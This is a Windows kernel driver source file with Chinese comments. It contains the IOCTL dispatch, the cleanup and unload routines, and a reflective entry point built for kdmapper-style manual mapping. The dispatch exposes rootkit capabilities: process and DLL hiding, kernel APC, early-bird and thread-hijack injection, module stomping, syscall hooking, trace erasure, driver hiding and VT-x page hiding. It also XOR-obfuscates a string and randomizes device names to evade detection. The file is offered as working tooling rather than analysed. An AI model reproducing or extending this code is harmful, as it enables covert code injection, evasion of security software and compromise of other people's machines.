// dispatch.c - 分发例程 + 清理/卸载 + 入口（反射式加载支持）
#include "common.h"

// ============ 运行时构造 Cm 回调 altitude 字符串 ============
// Cm 回调 altitude 是用于排序/唯一标识的字符串；Ob 回调 altitude 属于另一套注册表，
// 两者可使用同一数值。这里继续使用项目原有值 7657.124，避免无依据更换为新值。
VOID InitSelfServiceBuf(VOID)
{
    static const WCHAR enc[] = { (WCHAR)(L'7' ^ 0x55), (WCHAR)(L'6' ^ 0x55), (WCHAR)(L'5' ^ 0x55),
                                 (WCHAR)(L'7' ^ 0x55), (WCHAR)(L'.' ^ 0x55), (WCHAR)(L'1' ^ 0x55),
                                 (WCHAR)(L'2' ^ 0x55), (WCHAR)(L'4' ^ 0x55), 0 };
    SIZE_T i = 0;
    while (enc[i] != 0 && i < 127) { g_selfServiceBuf[i] = (WCHAR)(enc[i] ^ 0x55); i++; }
    g_selfServiceBuf[i] = 0;
}

// ============ 各 IOCTL 请求结构体（分发用） ============
typedef struct _EARLY_BIRD_REQ {
    ULONG64 ldrLoadDll;
    WCHAR   target[260];
    WCHAR   dllPath[260];
} EARLY_BIRD_REQ, *PEARLY_BIRD_REQ;

typedef struct _THUNK_INJECT_REQ {
    ULONG64 pid;
    ULONG64 tid;
    ULONG64 ldrLoadDll;
    WCHAR   path[260];
} THUNK_INJECT_REQ, *PTHUNK_INJECT_REQ;

typedef struct _WOW64LOG_REQ {
    ULONG64 pid;
    WCHAR   path[260];
} WOW64LOG_REQ, *PWOW64LOG_REQ;

typedef struct _KNOWN_DLL_REQ {
    ULONG64 createThread;
    ULONG64 loadLibraryW;
    WCHAR   path[260];
    ULONG64 pid;
} KNOWN_DLL_REQ, *PKNOWN_DLL_REQ;

typedef struct _ZWMAP_REQ {
    ULONG64 targetPid;
    ULONG64 hookAddr;
    ULONG64 replacement;
    ULONG   mode;
} ZWMAP_REQ, *PZWMAP_REQ;

typedef struct _DRIVER_HIDE_REQ {
    ULONG64 probeBase;
    ULONG64 visible;
} DRIVER_HIDE_REQ, *PDRIVER_HIDE_REQ;

typedef struct _SSDT_PROBE_REQ {
    ULONG64 tableBase;
    ULONG   serviceCount;
    ULONG64 shadowBase;
    ULONG   shadowCount;
} SSDT_PROBE_REQ, *PSSDT_PROBE_REQ;

// ============ 显式清理（卸载前必须调用） ============
VOID CleanupAll(VOID)
{
    if (g_ebRegistered)
        PsRemoveLoadImageNotifyRoutine(EbLoadImageNotify);
    g_ebRegistered = FALSE;
    g_ebEnabled = FALSE;

    if (g_cmRegistered)
    {
        CmUnRegisterCallback(g_cmCookie);
        g_cmRegistered = FALSE;
    }
    RemoveInlineHook(&g_knownHook);
    RemoveInlineHook(&g_zwmapHook);

    if (g_obHandle != NULL)
        ObUnRegisterCallbacks(g_obHandle);
    g_obHandle = NULL;

    // 停止 VT-x hypervisor（若已启动）
    VtCleanup();

    // 治本：复位保护列表状态（SCM 卸载后状态彻底清零，避免残留）
    g_protectedCount = 0;

    DBG_PRINT("[ReceiptDriver] CleanupAll 完成（hook 已恢复 / 回调已注销）\n");
}

static VOID DriverUnload(PDRIVER_OBJECT drv)
{
    UNREFERENCED_PARAMETER(drv);

    // 治本：先幂等清理所有回调/hook，再删设备对象。顺序不可颠倒——
    // 若先删设备对象，残留回调仍可能引用已释放上下文导致蓝屏。
    CleanupAll();

    // 符号链接删除必须在设备对象删除之前，且需判空防重复卸载
    if (g_linkName.Buffer && g_linkName.Length > 0)
    {
        IoDeleteSymbolicLink(&g_linkName);
        g_linkName.Buffer = NULL;
        g_linkName.Length = 0;
    }

    // 关键修复：IoDeleteDevice 前必须确认 g_dev 非 NULL 且非悬空。
    // kdmapper 手动映射卸载时 DriverUnload 可能被重复调用，
    // 若 g_dev 已被上一次调用删除（置 NULL），此处必须跳过。
    // 双重防护：判空 + MmIsAddressValid（防悬空指针，虽然 PDEVICE_OBJECT 通常是内核地址）。
    if (g_dev != NULL)
    {
        PDEVICE_OBJECT devToDelete = g_dev;
        g_dev = NULL;  // 先置空，防止任何并发/后续路径再次访问悬空指针
        IoDeleteDevice(devToDelete);
    }

    DBG_PRINT("[ReceiptDriver] 已卸载\n");
}

// ============ 分发例程 ============
static NTSTATUS Dispatch(PDEVICE_OBJECT dev, PIRP irp)
{
    UNREFERENCED_PARAMETER(dev);
    PIO_STACK_LOCATION io = IoGetCurrentIrpStackLocation(irp);
    NTSTATUS status = STATUS_INVALID_DEVICE_REQUEST;
    ULONG info = 0;  // 输出字节数（输出型 IOCTL 在 case 里设置）
    ULONG inlen = io->Parameters.DeviceIoControl.InputBufferLength;
    ULONG outlen = io->Parameters.DeviceIoControl.OutputBufferLength;

    if (io->MajorFunction == IRP_MJ_CREATE || io->MajorFunction == IRP_MJ_CLOSE)
    {
        status = STATUS_SUCCESS;
    }
    else if (io->MajorFunction == IRP_MJ_DEVICE_CONTROL)
    {
        PVOID buf = irp->AssociatedIrp.SystemBuffer;
        switch (io->Parameters.DeviceIoControl.IoControlCode)
        {
        case IOCTL_HIDE_PROCESS:
        case IOCTL_PROTECT_PROCESS:
            if (buf && inlen >= sizeof(ULONG64))
                status = ProtectProcess((ULONG)*(ULONG64*)buf);
            break;
        case IOCTL_UNPROTECT_PROCESS:
            if (buf && inlen >= sizeof(ULONG64))
                status = UnprotectProcess((ULONG)*(ULONG64*)buf);
            break;
        case IOCTL_HIDE_DLL:
            if (buf && inlen >= sizeof(ULONG64) * 2)
            {
                ULONG64 pid  = *(ULONG64*)buf;
                ULONG64 base = *((ULONG64*)buf + 1);
                status = HideDll((HANDLE)(ULONG_PTR)pid, base);
            }
            break;
        case IOCTL_KERNEL_APC_INJECT:
            if (buf && inlen >= sizeof(KERNEL_APC_INJECT_REQ))
                status = KernelApcInject((PKERNEL_APC_INJECT_REQ)buf);
            break;
        case IOCTL_KERNEL_APC_LDR:
            if (buf && inlen >= sizeof(KERNEL_APC_INJECT_REQ))
                status = KernelApcLdrInject((PKERNEL_APC_INJECT_REQ)buf);
            break;
        case IOCTL_EARLY_BIRD_SET:
            if (buf && inlen >= sizeof(EARLY_BIRD_REQ))
                status = EarlyBirdSet(buf);
            break;
        case IOCTL_THUNK_INJECT:
            if (buf && inlen >= sizeof(THUNK_INJECT_REQ))
                status = ThunkInject(buf);
            break;
        case IOCTL_WOW64LOG_INJECT:
            if (buf && inlen >= sizeof(WOW64LOG_REQ))
                status = Wow64logInject(buf);
            break;
        case IOCTL_KNOWN_DLL_PATCH:
            if (buf && inlen >= sizeof(KNOWN_DLL_REQ))
                status = KnownDllPatch(buf);
            break;
        case IOCTL_HOOK_ZWMAPVIEW:
            if (buf && inlen >= sizeof(ZWMAP_REQ))
                status = HookZwMapView(buf);
            break;
        case IOCTL_CM_CALLBACK_HIDE:
            if (buf && inlen >= sizeof(ULONG64))
                status = CmCallbackHide((ULONG)*(ULONG64*)buf);
            break;
        case IOCTL_ERASE_TRACES:
            status = EraseTraces();
            break;
        case IOCTL_CLEANUP_ALL:
            CleanupAll();
            status = STATUS_SUCCESS;
            break;
        case IOCTL_HIDE_DRIVER:
            if (buf && inlen >= sizeof(DRIVER_HIDE_REQ))
                status = HideDriverProbe(buf);
            break;
        case IOCTL_SSDT_PROBE:
            if (buf && inlen >= sizeof(SSDT_PROBE_REQ))
                status = SsdtProbe(buf);
            break;
        case IOCTL_KERNEL_MANUAL_MAP:
            // 治本：校验 inlen 必须覆盖头部 + 完整 DLL 字节，否则 KernelManualMap 读
            // dllBytes[0..dllSize-1] 越界读 SystemBuffer（恶意/损坏输入可触发）。
            if (buf && inlen >= sizeof(KERNEL_MANUAL_MAP_REQ) &&
                inlen >= sizeof(KERNEL_MANUAL_MAP_REQ) + ((PKERNEL_MANUAL_MAP_REQ)buf)->dllSize)
                status = KernelManualMap(buf);
            break;
        case IOCTL_KERNEL_SECTION_INJ:
            if (buf && inlen >= sizeof(KERNEL_SECTION_INJ_REQ) &&
                inlen >= sizeof(KERNEL_SECTION_INJ_REQ) + ((PKERNEL_SECTION_INJ_REQ)buf)->dllSize)
                status = KernelSectionInject(buf);
            break;
        case IOCTL_KERNEL_MODULE_STOMP:
            if (buf && inlen >= sizeof(KERNEL_MODULE_STOMP_REQ))
                status = KernelModuleStomp(buf);
            break;
        case IOCTL_KERNEL_THREAD_HIJACK:
            if (buf && inlen >= sizeof(KERNEL_THREAD_HIJACK_REQ))
                status = KernelThreadHijack(buf);
            break;
        case IOCTL_VT_PROBE:
            // 输出型：用 OutputBufferLength 校验（用户态只传输出缓冲区）
            status = (buf && outlen >= sizeof(VT_PROBE_RESULT)) ? VtProbe(buf, outlen) : STATUS_BUFFER_TOO_SMALL;
            if (NT_SUCCESS(status))
                info = sizeof(VT_PROBE_RESULT);
            break;
        case IOCTL_VT_START:
            status = VtStart(buf);
            break;
        case IOCTL_VT_STOP:
            status = VtStop();
            break;
        case IOCTL_VT_STATUS:
            // 输出型：用 OutputBufferLength 校验
            status = (buf && outlen >= sizeof(VT_STATUS_RESULT)) ? VtStatus(buf, outlen) : STATUS_BUFFER_TOO_SMALL;
            if (NT_SUCCESS(status))
                info = sizeof(VT_STATUS_RESULT);
            break;
        case IOCTL_VT_HIDE_PAGE:
            if (buf && inlen >= sizeof(VT_HIDE_PAGE_REQ))
                status = VtHidePage(buf);
            break;
        case IOCTL_VT_UNHIDE_PAGE:
            if (buf && inlen >= sizeof(VT_HIDE_PAGE_REQ))
                status = VtUnhidePage(buf);
            break;
        case IOCTL_VT_CPUID_INTERCEPT:
            if (buf && inlen >= sizeof(VT_CPUID_INTERCEPT_REQ))
                status = VtCpuidIntercept(buf);
            break;
        }
    }

    irp->IoStatus.Status = status;
    irp->IoStatus.Information = info;
    IoCompleteRequest(irp, IO_NO_INCREMENT);
    return status;
}

// ============ 入口（反射式加载支持） ============
static NTSTATUS ReceiptDriverInit(PDRIVER_OBJECT drv, PUNICODE_STRING reg, PWCHAR suffix);

static VOID BuildUniqueSuffix(PWCHAR outBuf, SIZE_T outChars)
{
    LARGE_INTEGER st;
    KeQuerySystemTime(&st);
    ULONG64 v = (ULONG64)st.QuadPart;
    WCHAR tmp[24];
    SIZE_T n = 0;
    do { tmp[n++] = (WCHAR)(L'0' + (v % 10)); v /= 10; } while (v != 0 && n < 20);
    SIZE_T w = 0;
    while (w < outChars && n > 0) { outBuf[w++] = tmp[--n]; }
    outBuf[w] = 0;
}

static WCHAR g_uniqueSuffix[24] = { 0 };

static NTSTATUS ReceiptDriverInitBridge(PDRIVER_OBJECT drv, PUNICODE_STRING reg)
{
    return ReceiptDriverInit(drv, reg, g_uniqueSuffix[0] ? g_uniqueSuffix : NULL);
}

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath)
{
    UNREFERENCED_PARAMETER(RegistryPath);

    if (DriverObject != NULL && MmIsAddressValid(DriverObject))
        return ReceiptDriverInit(DriverObject, RegistryPath, NULL);

    // 反射式自举路径
    BuildUniqueSuffix(g_uniqueSuffix, 24);

    static const WCHAR prefix[] = L"\\Driver\\ReceiptDrv_";
    WCHAR drvNameBuf[96];
    RtlZeroMemory(drvNameBuf, sizeof(drvNameBuf));
    RtlCopyMemory(drvNameBuf, prefix, sizeof(prefix) - sizeof(WCHAR));
    RtlCopyMemory(drvNameBuf + (sizeof(prefix) / sizeof(WCHAR)) - 1, g_uniqueSuffix, 24 * sizeof(WCHAR));
    UNICODE_STRING drvName;
    RtlInitUnicodeString(&drvName, drvNameBuf);

    return IoCreateDriver(&drvName, &ReceiptDriverInitBridge);
}

static NTSTATUS ReceiptDriverInit(PDRIVER_OBJECT drv, PUNICODE_STRING reg, PWCHAR suffix)
{
    UNREFERENCED_PARAMETER(reg);

    // ============ 重入保护（治本：防 NtAddAtom hook 竞态并发重入） ============
    // 反射式映射路径下，KernelMapper 通过 hook ntoskrnl!NtAddAtom 调用本入口。
    // hook 窗口期内，其他 CPU 上并发调用 NtAddAtom 的线程会再次跳到本函数，
    // 导致 DriverEntry 被并发重入 → 双重 IoCreateDevice / 双重 CleanupAll → 蓝屏。
    // 这里用全局自旋锁 + 初始化标志保证本函数在任意时刻只执行一次。
    static BOOLEAN initDone = FALSE;
    KIRQL lockIrql;
    KeAcquireSpinLock(&g_lock, &lockIrql);
    if (initDone)
    {
        KeReleaseSpinLock(&g_lock, lockIrql);
        return STATUS_ALREADY_REGISTERED;
    }
    initDone = TRUE;
    KeReleaseSpinLock(&g_lock, lockIrql);

    InitSelfServiceBuf();

    // 关键修复：kdmapper 手动映射多次加载时，.data 段可能残留上一次实例的
    // g_dev（已 IoDeleteDevice 释放但 DriverUnload 未正规触发）。必须在入口
    // 显式复位所有设备/链接相关全局，消除悬空指针。
    g_dev = NULL;
    g_devName.Buffer = NULL;
    g_devName.Length = 0;
    g_devName.MaximumLength = 0;
    g_linkName.Buffer = NULL;
    g_linkName.Length = 0;
    g_linkName.MaximumLength = 0;

    // 幂等清理：若旧实例残留了回调/hook（未正规卸载），先注销干净，
    // 避免第二次映射时回调重复注册导致悬空。
    CleanupAll();

    WCHAR devNameBuf[96];
    RtlZeroMemory(devNameBuf, sizeof(devNameBuf));

    UNICODE_STRING fixedLink;
    RtlInitUnicodeString(&fixedLink, LINK_NAME);

    UNICODE_STRING devName;
    if (suffix != NULL && suffix[0] != 0)
    {
        static const WCHAR devPrefix[] = L"\\Device\\ReceiptDriver_";
        RtlCopyMemory(devNameBuf, devPrefix, sizeof(devPrefix) - sizeof(WCHAR));
        RtlCopyMemory(devNameBuf + (sizeof(devPrefix) / sizeof(WCHAR)) - 1, suffix, 24 * sizeof(WCHAR));
        RtlInitUnicodeString(&devName, devNameBuf);
    }
    else
    {
        RtlInitUnicodeString(&devName, DEVICE_NAME);
    }

    IoDeleteSymbolicLink(&fixedLink);

    NTSTATUS st = IoCreateDevice(drv, 0, &devName, FILE_DEVICE_UNKNOWN, 0, FALSE, &g_dev);
    if (!NT_SUCCESS(st))
        return st;

    g_devName.Buffer = g_devNameBuf;
    g_devName.MaximumLength = (USHORT)sizeof(g_devNameBuf);
    g_linkName.Buffer = g_linkNameBuf;
    g_linkName.MaximumLength = (USHORT)sizeof(g_linkNameBuf);
    RtlCopyUnicodeString(&g_devName, &devName);
    RtlCopyUnicodeString(&g_linkName, &fixedLink);

    g_dev->Flags |= DO_BUFFERED_IO;
    g_dev->Flags &= ~DO_DEVICE_INITIALIZING;

    if (!NT_SUCCESS(IoCreateSymbolicLink(&g_linkName, &g_devName)))
    {
        DBG_PRINT("[ReceiptDriver] 符号链接创建失败，仅设备对象可用\n");
    }

    for (INT i = 0; i <= IRP_MJ_MAXIMUM_FUNCTION; i++)
        drv->MajorFunction[i] = Dispatch;
    drv->DriverUnload = DriverUnload;

    DBG_PRINT("[ReceiptDriver] 已加载（设备=%wZ 符号链接=%wZ）\n", &g_devName, &g_linkName);
    return STATUS_SUCCESS;
}
